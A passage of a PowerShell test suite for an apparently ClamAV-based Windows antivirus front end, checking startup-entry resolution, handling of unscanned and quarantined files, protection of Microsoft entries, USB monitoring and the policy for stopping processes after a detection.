    Check 'Reanalisis: el recorrido aplica las exclusiones' ($tg.Contains((Join-Path $rx 'Normal')) -and $tg.Contains((Join-Path $rx 'suelto.exe')) -and @($tg | Where-Object { $_ -like '*Excluida*' -or $_ -like '*System Volume Information*' -or $_ -ieq $rx }).Count -eq 0) ($tg -join ' | ')
} catch {
    Check 'Reanalisis: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# 2. Variables de las entradas de usuario: con el perfil del usuario, no con el de SYSTEM.
try {
    $vars = [ClamGuard.UserEnvironment]::Build('C:\Users\Ana', $null, $null)
    Check 'Variables de usuario: valores por defecto del perfil' ($vars['USERPROFILE'] -eq 'C:\Users\Ana' -and $vars['APPDATA'] -eq 'C:\Users\Ana\AppData\Roaming' -and $vars['LOCALAPPDATA'] -eq 'C:\Users\Ana\AppData\Local' -and $vars['TEMP'] -eq 'C:\Users\Ana\AppData\Local\Temp' -and $vars['TMP'] -eq 'C:\Users\Ana\AppData\Local\Temp' -and $vars['HOMEDRIVE'] -eq 'C:' -and $vars['HOMEPATH'] -eq '\Users\Ana' -and $vars['USERNAME'] -eq 'Ana') (($vars.GetEnumerator() | ForEach-Object { $_.Key + '=' + $_.Value }) -join ' ')
    $envVals = New-Object 'System.Collections.Generic.Dictionary[string,string]'
    $envVals['TEMP'] = '%USERPROFILE%\Temporal'
    $envVals['OneDrive'] = '%USERPROFILE%\OneDrive'
    $vol = New-Object 'System.Collections.Generic.Dictionary[string,string]'
    $vol['APPDATA'] = 'D:\Perfiles\Ana\Roaming'
    $vars2 = [ClamGuard.UserEnvironment]::Build('C:\Users\Ana', $envVals, $vol)
    Check 'Variables de usuario: Environment y Volatile Environment del usuario' ($vars2['TEMP'] -eq 'C:\Users\Ana\Temporal' -and $vars2['OneDrive'] -eq 'C:\Users\Ana\OneDrive' -and $vars2['APPDATA'] -eq 'D:\Perfiles\Ana\Roaming') (($vars2.GetEnumerator() | ForEach-Object { $_.Key + '=' + $_.Value }) -join ' ')

    $ue = New-Object ClamGuard.StartupEntry
    $ue.Location = [ClamGuard.StartupLocation]::RunKey
    $ue.Scope = 'S-1-5-21-1-2-3-1001'; $ue.Name = 'Usuario'; $ue.Source = 'test'
    $ue.Command = '"%APPDATA%\x\evil.exe" /min'
    $ue.Variables = $vars
    $noFile = [Func[string,bool]]{ param($p) $false }
    $lt = [ClamGuard.StartupCommand]::ResolveEntry($ue, $noFile)
    Check 'Variables de usuario: %APPDATA% de una entrada de usuario va a su perfil' ($lt.Executable -eq 'C:\Users\Ana\AppData\Roaming\x\evil.exe') "exe=$($lt.Executable)"
    $ue.Command = '%SystemRoot%\System32\rundll32.exe "%LOCALAPPDATA%\y\carga.dll",Inicio'
    $lt = [ClamGuard.StartupCommand]::ResolveEntry($ue, $noFile)
    Check 'Variables de usuario: tambien en la carga util de un lanzador y con variables del sistema' ($lt.Payload -eq 'C:\Users\Ana\AppData\Local\y\carga.dll' -and $lt.Executable -eq (Join-Path $env:SystemRoot 'System32\rundll32.exe')) "exe=$($lt.Executable) payload=$($lt.Payload)"

    $taskXml = '<?xml version="1.0" encoding="UTF-16"?><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Principals><Principal id="Author"><UserId>S-1-5-21-1-2-3-1001</UserId></Principal></Principals><Actions Context="Author"><Exec><Command>%LOCALAPPDATA%\u\u.exe</Command></Exec></Actions></Task>'
    Check 'Variables de usuario: usuario de una tarea programada' ([ClamGuard.SystemStartupSource]::TaskUserId($taskXml) -eq 'S-1-5-21-1-2-3-1001') ([ClamGuard.SystemStartupSource]::TaskUserId($taskXml))

    # Con una fuente falsa: la entrada de usuario se analiza en su perfil y su amenaza se detecta.
    $rfa = New-Object RfActions
    $rfs = New-Object RfSource
    $rfDir = Join-Path $work 'rf-startup'
    New-Item -ItemType Directory -Force -Path $rfDir | Out-Null
    $rfm = $rfa.Create($rfs, (Join-Path $rfDir 'baseline-vars.json'))
    # El usuario ya se conoce (su primera aparicion se incorpora sin avisar).
    $ue0 = New-Object ClamGuard.StartupEntry
    $ue0.Location = [ClamGuard.StartupLocation]::RunKey
    $ue0.Scope = 'S-1-5-21-1-2-3-1001'; $ue0.Name = 'Previa'; $ue0.Source = 'test'; $ue0.Command = 'C:\Program Files\P\p.exe'
    $rfs.Entries.Add($ue0)
    $rfm.Poll()
    $evil = 'C:\Users\Ana\AppData\Roaming\x\evil.exe'
    [void]$rfa.Existing.Add($evil); [void]$rfa.Infected.Add($evil)
    $ue.Command = '"%APPDATA%\x\evil.exe" /min'
    $rfs.Entries.Add($ue)
    $rfm.Poll()
    $ev = $rfm.LastEvents
    Check 'Variables de usuario: la entrada de usuario se analiza en su perfil y es amenaza' ($rfa.Scanned -contains $evil -and $ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $ev[0].Target -eq $evil -and $rfa.Removed -contains 'Usuario') ("scans=" + ($rfa.Scanned -join ',') + " n=" + $ev.Count)
} catch {
    Check 'Variables de usuario: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# 3. Entradas sin analizar: "No analizado" con el motivo; si el archivo esta en cuarentena, amenaza y se retira.
try {
    $rfa = New-Object RfActions
    $rfs = New-Object RfSource
    $rfm = $rfa.Create($rfs, (Join-Path $rfDir 'baseline-noscan.json'))
    $rfm.Poll()
    $gone = 'C:\Users\Ana\AppData\Roaming\q\dropper.exe'
    $rfa.InQuarantine[$gone] = 'Win.Trojan.Dropper-1'
    $miss = 'C:\Users\Ana\AppData\Roaming\m\perdido.exe'
    $big = 'C:\Program Files\Grande\grande.exe'
    $lim = 'C:\Program Files\Limites\limites.exe'
    [void]$rfa.Existing.Add($big); [void]$rfa.TooBig.Add($big)
    [void]$rfa.Existing.Add($lim); [void]$rfa.Limits.Add($lim)
    foreach ($pair in @(@('Cuarentena', $gone), @('Perdido', $miss), @('Grande', $big), @('Limites', $lim))) {
        $x = New-Object ClamGuard.StartupEntry
        $x.Location = [ClamGuard.StartupLocation]::RunKey
        $x.Scope = 'HKLM64'; $x.Name = $pair[0]; $x.Source = 'test'; $x.Command = '"' + $pair[1] + '"'
        $rfs.Entries.Add($x)
    }
    $rfm.Poll()
    $ev = @($rfm.LastEvents)
    $byName = @{}
    foreach ($e in $ev) { $byName[$e.Name] = $e }
    $eq = $byName['Cuarentena']
    Check 'Sin analizar: el archivo ya en cuarentena cuenta como amenaza y se quita del inicio' ($eq -ne $null -and $eq.Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $eq.Signature -eq 'Win.Trojan.Dropper-1' -and $eq.Removed -and $rfa.Removed -contains 'Cuarentena' -and -not ($rfa.Quarantined -contains $gone)) ("verdict=" + $eq.Verdict + " removed=" + $eq.Removed)
    $em = $byName['Perdido']
    Check 'Sin analizar: un archivo que no existe es No analizado y no se quita' ($em -ne $null -and $em.Verdict -eq [ClamGuard.StartupVerdict]::NotScanned -and $em.Note -eq [ClamGuard.StartupMonitor]::NoteMissing -and -not ($rfa.Removed -contains 'Perdido')) ("verdict=" + $em.Verdict + " note=" + $em.Note)
    $eb = $byName['Grande']
    Check 'Sin analizar: demasiado grande es No analizado en el primer sondeo' ($eb -ne $null -and $eb.Verdict -eq [ClamGuard.StartupVerdict]::NotScanned -and $eb.Note -eq [ClamGuard.StartupMonitor]::NoteTooBig) ("verdict=" + $eb.Verdict + " note=" + $eb.Note)
    $el = $byName['Limites']
    Check 'Sin analizar: limites del motor superados es No analizado con nota' ($el -ne $null -and $el.Verdict -eq [ClamGuard.StartupVerdict]::NotScanned -and $el.Note -eq [ClamGuard.StartupMonitor]::NoteTooBig -and -not ($rfa.Removed -contains 'Limites')) ("verdict=" + $el.Verdict + " note=" + $el.Note)
    Check 'Sin analizar: la nota del archivo inexistente dice el motivo' ([ClamGuard.StartupMonitor]::NoteMissing.EndsWith('el archivo no existe') -and [ClamGuard.StartupMonitor]::NoteTooBig.EndsWith('demasiado grande para analizar'))

    $ns = New-Object ClamGuard.StartupEvent
    $ns.Name = 'X'; $ns.Verdict = [ClamGuard.StartupVerdict]::NotScanned; $ns.Note = [ClamGuard.StartupMonitor]::NoteMissing
    Check 'Sin analizar: la lista muestra No analizado' ([ClamGuard.HistoryPage]::StartupStatus($ns) -eq 'No analizado') ([ClamGuard.HistoryPage]::StartupStatus($ns))
    $old = New-Object ClamGuard.StartupEvent
    $old.Name = 'Y'; $old.Verdict = [ClamGuard.StartupVerdict]::Clean; $old.Note = 'Sin analizar: no se encontr' + [char]0xF3 + ' el archivo'
    Check 'Sin analizar: los eventos antiguos sin analizar tampoco dicen Limpio' ([ClamGuard.HistoryPage]::StartupStatus($old) -eq 'No analizado') ([ClamGuard.HistoryPage]::StartupStatus($old))
    $t = $null; $x = $null; $i = [System.Windows.Forms.ToolTipIcon]::None
    $shown = [ClamGuard.MainForm]::StartupBalloon($ns, [ref]$t, [ref]$x, [ref]$i)
    Check 'Sin analizar: el aviso dice que no se analizo' ($shown -and $x.Contains('sin analizar')) $x
    foreach ($k in @([ClamGuard.StartupMonitor]::NoteMissing, [ClamGuard.StartupMonitor]::NoteTooBig, [ClamGuard.StartupMonitor]::NoteNotScanned, 'No analizado', ('{0} se ha a' + [char]0xF1 + 'adido al inicio de Windows sin analizar'))) {
        Check ('Sin analizar: texto traducido: ' + $k) ($enDict.ContainsKey($k) -and -not [string]::IsNullOrEmpty($enDict[$k]))
    }
    Check 'Sin analizar: sin entrada en cuarentena para una ruta desconocida' ([ClamGuard.QuarantineStore]::FindByOriginalPath('C:\no\existe\nada.exe') -eq $null)
} catch {
    Check 'Sin analizar: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# 4. Quitar del inicio a mano: nunca algo de Microsoft en Windows, de Defender ni tareas de \Microsoft\.
$rfKey = 'Software\ClamGuardTest\Rf\Run'
$prevTrustRf = [ClamGuard.StartupRemover]::IsTrustedMicrosoft
$prevProtRf = $null
try { $prevProtRf = [ClamGuard.StartupRemover]::IsProtectedMicrosoft } catch { }
try {
    $shell32 = Join-Path $env:WINDIR 'System32\shell32.dll'
    $rk = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($rfKey)
    $rk.SetValue('MsRundll', ('rundll32.exe "' + $shell32 + '",Control_RunDLL'))
    $rk.SetValue('Defender', '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1-0\MSASCuiL.exe"')
    $rk.Close()
    [ClamGuard.StartupRemover]::IsTrustedMicrosoft = [Func[string,bool]]{ param($p) $p -ieq $shell32 -or $p -like '*\rundll32.exe' }
    [ClamGuard.StartupRemover]::IsProtectedMicrosoft = [Func[string,bool]]{ param($p) $p -like '*\Windows Defender\Platform\*' }
    $me = New-Object ClamGuard.StartupEntry
    $me.Location = [ClamGuard.StartupLocation]::RunKey; $me.Scope = 'S-1-5-21-1-2-3-1001'; $me.Name = 'MsRundll'
    $me.Command = 'rundll32.exe "' + $shell32 + '",Control_RunDLL'
    $me.Source = 'HKEY_CURRENT_USER\' + $rfKey
    $err = $null
    $ok = [ClamGuard.StartupRemover]::RemoveByUser($me, $false, [ref]$err)
    $left = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($rfKey).GetValue('MsRundll')
    Check 'Quitar a mano: rundll32 con una DLL de Windows firmada por Microsoft se rechaza' (-not $ok -and $left -ne $null -and $err -eq [ClamGuard.StartupRemover]::ErrorMicrosoft) "ok=$ok err=$err"
    $ok = [ClamGuard.StartupRemover]::Remove($me, [ref]$err)
    $left = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($rfKey).GetValue('MsRundll')
    Check 'Quitar: tampoco por la via del motor' (-not $ok -and $left -ne $null) "ok=$ok"

    $de = New-Object ClamGuard.StartupEntry
    $de.Location = [ClamGuard.StartupLocation]::RunKey; $de.Scope = 'S-1-5-21-1-2-3-1001'; $de.Name = 'Defender'
    $de.Command = '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1-0\MSASCuiL.exe"'
    $de.Source = 'HKEY_CURRENT_USER\' + $rfKey
    $ok = [ClamGuard.StartupRemover]::RemoveByUser($de, $true, [ref]$err)
    $left = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($rfKey).GetValue('Defender')
    Check 'Quitar a mano: un archivo de Windows Defender se rechaza aunque sea amenaza' (-not $ok -and $left -ne $null -and $err -eq [ClamGuard.StartupRemover]::ErrorMicrosoft) "ok=$ok err=$err"

    $te = New-Object ClamGuard.StartupEntry
    $te.Location = [ClamGuard.StartupLocation]::ScheduledTask; $te.Scope = 'System'; $te.Name = 'Microsoft\Windows\Prueba\NoExiste'
    $te.Command = 'C:\Users\Public\tarea.exe'
    $te.Source = Join-Path $work 'no-existe-tarea'
    $ok = [ClamGuard.StartupRemover]::RemoveByUser($te, $false, [ref]$err)
    Check 'Quitar a mano: una tarea de \Microsoft\ se rechaza' (-not $ok -and $err -eq [ClamGuard.StartupRemover]::ErrorMicrosoftTask) "ok=$ok err=$err"
    Check 'Quitar a mano: el rechazo de la tarea esta traducido' ($enDict.ContainsKey([ClamGuard.StartupRemover]::ErrorMicrosoftTask))

    [ClamGuard.StartupRemover]::IsTrustedMicrosoft = [Func[string,bool]]{ param($p) $false }
    $ok = [ClamGuard.StartupRemover]::RemoveByUser($me, $true, [ref]$err)
    $left = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($rfKey).GetValue('MsRundll')
    Check 'Quitar a mano: con una carga util que no es de Microsoft se retira' ($ok -and $left -eq $null) "err=$err"
} catch {
    Check 'Quitar a mano: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    try { [ClamGuard.StartupRemover]::IsTrustedMicrosoft = $prevTrustRf } catch { }
    try { [ClamGuard.StartupRemover]::IsProtectedMicrosoft = $prevProtRf } catch { }
    try { [Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree('Software\ClamGuardTest', $false) } catch { }
}

# 5. USB: solo se vigila una unidad si sus avisos de expulsion quedaron registrados.
try {
    $rs5 = New-Object ClamGuard.AppSettings
    $rs5.ScanRemovableDrives = $true
    $u5 = New-Object RfUsb
    $w5 = New-Object ClamGuard.RemovableDriveWatcher ([RfUsb]::Fixed($rs5)), ([Threading.CancellationToken]::None)
    $u5.Attach($w5)
    $u5.Add('X:\', 'RF000001')
    $w5.Poll()
    Check 'USB sin avisos: sin notificador se analiza pero no se vigila' ($u5.Scanned.Count -eq 1 -and $w5.ConnectedRoots.Count -eq 0) ("analisis=" + $u5.Scanned.Count + " raices=" + ($w5.ConnectedRoots -join ','))

    $n5 = New-Object RfRemoval
    $n5.Fail = $true
    $w5.RemovalNotifier = $n5
    $w5.Poll()
    Check 'USB sin avisos: si el registro falla no se vigila' ($w5.ConnectedRoots.Count -eq 0 -and $u5.Scanned.Count -eq 1) ($w5.ConnectedRoots -join ',')
    $n5.Fail = $false
    $w5.Poll()
    Check 'USB sin avisos: se reintenta el registro y entonces se vigila' ($w5.ConnectedRoots.Count -eq 1 -and $n5.Tracked.Count -eq 1 -and $u5.Scanned.Count -eq 1) ("raices=" + ($w5.ConnectedRoots -join ',') + " registros=" + $n5.Tracked.Count)
    $w5.Poll()
    Check 'USB sin avisos: una vez registrado no se repite' ($n5.Tracked.Count -eq 1)

    # Expulsion fallida y nuevo registro que falla: deja de vigilarse.
    $n5.FireQueryRemove('X:\')
    $n5.Fail = $true
    $n5.FireQueryRemoveFailed('X:\')
    Check 'USB sin avisos: si al volver no se puede registrar no se vigila' ($w5.ConnectedRoots.Count -eq 0) ($w5.ConnectedRoots -join ',')
    $n5.Fail = $false
    $w5.Poll()
    Check 'USB sin avisos: y se reintenta en la siguiente revision' ($w5.ConnectedRoots.Count -eq 1) ($w5.ConnectedRoots -join ',')

    # Un notificador que lanza excepciones: tampoco se vigila.
    $u5.Add('Y:\', 'RF000002')
    $n5.Throw = $true
    $threw = $null
    try { $w5.Poll() } catch { $threw = $_.Exception.Message }
    Check 'USB sin avisos: un registro que lanza excepcion no vigila la unidad' ($threw -eq $null -and -not ($w5.ConnectedRoots -contains 'Y:\') -and $u5.Scanned -contains 'Y:\') ("raices=" + ($w5.ConnectedRoots -join ',') + " " + $threw)
    $n5.Throw = $false
} catch {
    Check 'USB sin avisos: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

Section 'Procesos: corte por deteccion'
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class PkSource : ClamGuard.IProcessSource
{
    public List<ClamGuard.ProcessIdentity> Images = new List<ClamGuard.ProcessIdentity>();
    public List<ClamGuard.ProcessIdentity> Modules = new List<ClamGuard.ProcessIdentity>();
    public IList<ClamGuard.ProcessIdentity> ProcessesWithImage(string path)
    {
        List<ClamGuard.ProcessIdentity> r = new List<ClamGuard.ProcessIdentity>();
        foreach (ClamGuard.ProcessIdentity p in Images) if (string.Equals(p.Image, path, StringComparison.OrdinalIgnoreCase)) r.Add(p);
        return r;
    }
    public IList<ClamGuard.ProcessIdentity> ProcessesWithModule(string dllPath) { return new List<ClamGuard.ProcessIdentity>(Modules); }
    public static ClamGuard.ProcessIdentity P(int pid, string image)
    {
        ClamGuard.ProcessIdentity p = new ClamGuard.ProcessIdentity();
        p.Pid = pid; p.StartTime = 1000 + pid; p.Image = image;
        return p;
    }
}
public class PkKill
{
    public List<int> Killed = new List<int>();
    public ClamGuard.KillOutcome Result = ClamGuard.KillOutcome.Exited;
    public ClamGuard.KillOutcome Kill(ClamGuard.ProcessIdentity p) { Killed.Add(p.Pid); return Result; }
    public Func<ClamGuard.ProcessIdentity, ClamGuard.KillOutcome> AsFunc() { return Kill; }
}
public static class PkPred
{
    public static Func<string, bool> Never() { return delegate (string s) { return false; }; }
    public static Func<string, bool> Always() { return delegate (string s) { return true; }; }
    public static Func<string, bool> Is(string name)
    {
        return delegate (string s) { return s != null && s.EndsWith(name, StringComparison.OrdinalIgnoreCase); };
    }
}
"@
    $PKP = [ClamGuard.ProcessKillPolicy]
    $KD = [ClamGuard.KillDecision]
    $no = [PkPred]::Never(); $yes = [PkPred]::Always()
    $evil = 'C:\Users\u\AppData\Local\Temp\evil.exe'
    $signedApp = 'C:\Program Files\App\app.exe'

    Check 'Politica: sin firma y deteccion firme se corta' ($PKP::Decide($evil, 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: firmado en Program Files con deteccion firme se corta' ($PKP::Decide($signedApp, 'Win.Trojan.X', $no, $yes, $no) -eq $KD::Kill)
    Check 'Politica: firmado con deteccion heuristica no se corta' ($PKP::Decide($signedApp, 'Heuristics.Encrypted.Zip', $no, $yes, $no) -eq $KD::SignedHeuristic)
    Check 'Politica: PUA sin firma se corta' ($PKP::Decide($evil, 'PUA.Win.Tool', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: PUA firmado no se corta' ($PKP::Decide($signedApp, 'PUA.Win.Tool', $no, $yes, $no) -eq $KD::SignedHeuristic)
    Check 'Politica: Microsoft protegido no se corta' ($PKP::Decide('C:\Windows\System32\svchost.exe', 'Win.Trojan.X', $yes, $yes, $no) -eq $KD::Protected)
    Check 'Politica: lsass.exe no se corta' ($PKP::Decide('lsass.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Protected)
    Check 'Politica: imagen permitida no se corta' ($PKP::Decide($evil, 'Win.Trojan.X', $no, $no, $yes) -eq $KD::Allowed)
    Check 'Politica: sin imagen no se corta' ($PKP::Decide($null, 'Win.Trojan.X', $no, $no, $no) -eq $KD::Protected)
    $crit = @('csrss.exe','wininit.exe','winlogon.exe','smss.exe','lsass.exe','services.exe','System','Registry','clamd.exe','freshclam.exe','clamscan.exe','ClamGuard.exe','C:\Program Files\ClamAV\clamd.exe')
    $notCrit = @($crit | Where-Object { -not $PKP::IsCriticalName($_) })
    Check 'Politica: nombres criticos, ClamGuard y ClamAV' ($notCrit.Count -eq 0) ($notCrit -join ',')
    Check 'Politica: un nombre cualquiera no es critico' (-not $PKP::IsCriticalName($evil) -and -not $PKP::IsCriticalName('notepad.exe'))
    # Con ruta, los nombres criticos solo cuentan en su carpeta.
    Check 'Politica: lsass.exe en Temp se corta' ($PKP::Decide('C:\Users\a\AppData\Local\Temp\lsass.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: lsass.exe en System32 no se corta' ($PKP::Decide((Join-Path $env:WINDIR 'System32\lsass.exe'), 'Win.Trojan.X', $no, $no, $no) -eq $KD::Protected)
    Check 'Politica: csrss.exe en SysWOW64 es critico' ($PKP::IsCriticalName((Join-Path $env:WINDIR 'SysWOW64\csrss.exe')))
    Check 'Politica: csrss.exe en una subcarpeta de System32 no es critico' (-not $PKP::IsCriticalName((Join-Path $env:WINDIR 'System32\Tasks\csrss.exe')))
    Check 'Politica: clamd.exe en Descargas se corta' ($PKP::Decide('C:\Users\a\Downloads\clamd.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: ClamGuard.exe en su carpeta de instalacion es critico' ($PKP::IsCriticalName((Join-Path $env:ProgramFiles 'ClamGuard\ClamGuard.exe')))
    Check 'Politica: ClamGuard.exe en Temp no es critico' (-not $PKP::IsCriticalName('C:\Users\a\AppData\Local\Temp\ClamGuard.exe'))
    # ClamGuard y ClamAV: solo archivos exactos, nunca su carpeta.
    $ownSaved = $PKP::OwnExePath
    try {
        $PKP::OwnExePath = 'C:\Users\a\Downloads\cg\ClamGuard.exe'
        Check 'Politica: el ClamGuard en marcha (ruta exacta) es critico' ($PKP::IsCriticalName('C:\Users\a\Downloads\cg\ClamGuard.exe'))
        Check 'Politica: clamd.exe en una subcarpeta del ClamGuard en marcha se corta' ($PKP::Decide('C:\Users\a\Downloads\cg\sub\clamd.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
        Check 'Politica: clamd.exe junto al ClamGuard en marcha se corta' ($PKP::Decide('C:\Users\a\Downloads\cg\clamd.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
        Check 'Politica: ClamGuard.exe en una subcarpeta del ClamGuard en marcha se corta' ($PKP::Decide('C:\Users\a\Downloads\cg\sub\ClamGuard.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    } finally {
        $PKP::OwnExePath = $ownSaved
    }
    Check 'Politica: clamd.exe en Program Files\ClamAV no se corta' ($PKP::Decide((Join-Path $env:ProgramFiles 'ClamAV\clamd.exe'), 'Win.Trojan.X', $no, $no, $no) -eq $KD::Protected)
    Check 'Politica: clamd.exe en una subcarpeta de ClamAV se corta' ($PKP::Decide((Join-Path $env:ProgramFiles 'ClamAV\sub\clamd.exe'), 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: ClamGuard.exe en una subcarpeta de la instalacion se corta' ($PKP::Decide((Join-Path $env:ProgramFiles 'ClamGuard\sub\ClamGuard.exe'), 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill)
    Check 'Politica: ClamAV configurado fuera de Program Files no protege' (-not $PKP::IsOwnBinary('C:\Users\a\x\clamd.exe', 'C:\Users\a\x') -and ($PKP::Decide('C:\Users\a\x\clamd.exe', 'Win.Trojan.X', $no, $no, $no) -eq $KD::Kill))
    $cfgDir = Join-Path $work 'ClamAVcfg'; New-Item -ItemType Directory -Force $cfgDir | Out-Null
    Check 'Politica: ClamAV configurado que existe pero fuera de Program Files no protege' (-not $PKP::IsOwnBinary((Join-Path $cfgDir 'clamd.exe'), $cfgDir))
    Check 'Politica: ClamAV configurado que no existe no protege' (-not $PKP::IsOwnBinary((Join-Path $env:ProgramFiles 'NoExisteClamAV-cg\clamd.exe'), (Join-Path $env:ProgramFiles 'NoExisteClamAV-cg')))
    Check 'Politica: ClamAV configurado en Program Files protege sus ejecutables' ($PKP::IsOwnBinary((Join-Path $env:ProgramFiles 'Common Files\clamscan.exe'), (Join-Path $env:ProgramFiles 'Common Files')))
    $thrower = [Func[string,bool]]{ param($s) throw 'falla' }
    Check 'Politica: si una comprobacion falla no se corta' ($PKP::Decide($evil, 'Win.Trojan.X', $thrower, $no, $no) -ne $KD::Kill)

    $PT = [ClamGuard.ProcessTerminator]
    # Dos procesos de la imagen detectada.
    $src = New-Object PkSource
    $src.Images.Add([PkSource]::P(5100, $evil)); $src.Images.Add([PkSource]::P(5200, $evil))
    $src.Images.Add([PkSource]::P(5300, 'C:\otro\bueno.exe'))
    $k = New-Object PkKill
    $r = $PT::StopForDetection($evil, 'Win.Trojan.X', $src, $k.AsFunc(), $no, $no, $no)
    Check 'Corte: se llama a kill por cada proceso de la imagen' ($k.Killed.Count -eq 2 -and $k.Killed -contains 5100 -and $k.Killed -contains 5200) ($k.Killed -join ',')
    Check 'Corte: dos procesos detenidos' ($r.Stopped -eq 2 -and $r.Protected -eq 0 -and $r.Failed -eq 0) ("{0}/{1}/{2}" -f $r.Stopped, $r.Protected, $r.Failed)
    Check 'Corte: la nota dice Proceso detenido' ($r.Note -like '*Proceso detenido*' -and $r.Note -like '*5100*' -and $r.Note -like '*5200*') $r.Note

    # DLL detectada cargada en explorer (protegido) y en evil.exe.
    $dll = 'C:\Users\u\AppData\Local\Temp\x.dll'
    $src2 = New-Object PkSource
    $src2.Modules.Add([PkSource]::P(6100, 'C:\Windows\explorer.exe')); $src2.Modules.Add([PkSource]::P(6200, $evil))
    $k2 = New-Object PkKill
    $r2 = $PT::StopForDetection($dll, 'Win.Trojan.X', $src2, $k2.AsFunc(), [PkPred]::Is('explorer.exe'), $no, $no)
    Check 'Corte DLL: solo se corta evil.exe' ($k2.Killed.Count -eq 1 -and $k2.Killed[0] -eq 6200) ($k2.Killed -join ',')
    Check 'Corte DLL: uno protegido y uno detenido' ($r2.Protected -eq 1 -and $r2.Stopped -eq 1) ("{0}/{1}/{2}" -f $r2.Stopped, $r2.Protected, $r2.Failed)
    Check 'Corte DLL: la nota dice protegido' ($r2.Note -like '*protegido*') $r2.Note

    # Un exe no busca modulos.
    $src2b = New-Object PkSource
    $src2b.Modules.Add([PkSource]::P(6300, $evil))
    $k2b = New-Object PkKill
    $r2b = $PT::StopForDetection('C:\x\otro.exe', 'Win.Trojan.X', $src2b, $k2b.AsFunc(), $no, $no, $no)
    Check 'Corte: un exe no corta procesos que lo tengan abierto como modulo' ($k2b.Killed.Count -eq 0 -and $r2b.Stopped -eq 0)

    # Heuristica en un programa firmado: no se cierra.
    $src3 = New-Object PkSource
    $src3.Images.Add([PkSource]::P(7100, $signedApp))
    $k3 = New-Object PkKill
    $r3 = $PT::StopForDetection($signedApp, 'Heuristics.Encrypted.Zip', $src3, $k3.AsFunc(), $no, $yes, $no)
    Check 'Corte: programa firmado con heuristica no se cierra' ($k3.Killed.Count -eq 0 -and $r3.Stopped -eq 0 -and $r3.Protected -eq 1) ("{0}/{1}" -f $k3.Killed.Count, $r3.Protected)
    Check 'Corte: la nota explica la heuristica en un programa firmado' ($r3.Note -eq [ClamGuard.ProcessTerminator]::NoteSignedHeuristic -and $r3.Note -like '*detecci?n heur?stica en un programa firmado*') $r3.Note

    # Archivo permitido: no se corta y la nota lo dice.
    $k3b = New-Object PkKill
    $r3b = $PT::StopForDetection($signedApp, 'Win.Trojan.X', $src3, $k3b.AsFunc(), $no, $no, $yes)
    Check 'Corte: archivo permitido no se corta' ($k3b.Killed.Count -eq 0 -and $r3b.Protected -eq 1 -and $r3b.Stopped -eq 0) ("{0}/{1}" -f $k3b.Killed.Count, $r3b.Protected)
    Check 'Corte: la nota dice archivo permitido' ($r3b.Note -eq [ClamGuard.ProcessTerminator]::NoteAllowed -and $r3b.Note -like '*archivo permitido*' -and $r3b.Note -notlike '*protegido*') $r3b.Note

    # PID reutilizado: kill devuelve NotVerified.
    $src4 = New-Object PkSource
    $src4.Images.Add([PkSource]::P(8100, $evil))
    $k4 = New-Object PkKill; $k4.Result = [ClamGuard.KillOutcome]::NotVerified
    $r4 = $PT::StopForDetection($evil, 'Win.Trojan.X', $src4, $k4.AsFunc(), $no, $no, $no)
    Check 'Corte: PID reutilizado no cuenta como detenido ni como fallo' ($k4.Killed.Count -eq 1 -and $r4.Stopped -eq 0 -and $r4.Failed -eq 0) ("{0}/{1}" -f $r4.Stopped, $r4.Failed)

    # Sigue en marcha: fallo con motivo.
    $k5 = New-Object PkKill; $k5.Result = [ClamGuard.KillOutcome]::StillRunning
    $r5 = $PT::StopForDetection($evil, 'Win.Trojan.X', $src4, $k5.AsFunc(), $no, $no, $no)
    Check 'Corte: si sigue en marcha cuenta como fallo' ($r5.Failed -eq 1 -and $r5.Stopped -eq 0 -and $r5.Note -like '*No se pudo detener: *') $r5.Note

    # PID de sistema: nunca.
    $src6 = New-Object PkSource
    $src6.Images.Add([PkSource]::P(4, $evil))
    $k6 = New-Object PkKill
    $r6 = $PT::StopForDetection($evil, 'Win.Trojan.X', $src6, $k6.AsFunc(), $no, $no, $no)
    Check 'Corte: PID 4 o menor nunca se corta' ($k6.Killed.Count -eq 0 -and $r6.Protected -eq 1)

    # El propio proceso (PID de quien corta): nunca.
    $src6b = New-Object PkSource
    $src6b.Images.Add([PkSource]::P($PID, $evil))
    $k6b = New-Object PkKill
    $r6b = $PT::StopForDetection($evil, 'Win.Trojan.X', $src6b, $k6b.AsFunc(), $no, $no, $no)
    Check 'Corte: el propio proceso nunca se corta' ($k6b.Killed.Count -eq 0 -and $r6b.Protected -eq 1) ("{0}/{1}" -f $k6b.Killed.Count, $r6b.Protected)

    # Sin procesos.
    $k7 = New-Object PkKill
    $r7 = $PT::StopForDetection($evil, 'Win.Trojan.X', (New-Object PkSource), $k7.AsFunc(), $no, $no, $no)
    Check 'Corte: sin procesos no hay nada que anotar' ($r7.Stopped -eq 0 -and [string]::IsNullOrEmpty($r7.Note) -and $k7.Killed.Count -eq 0) $r7.Note

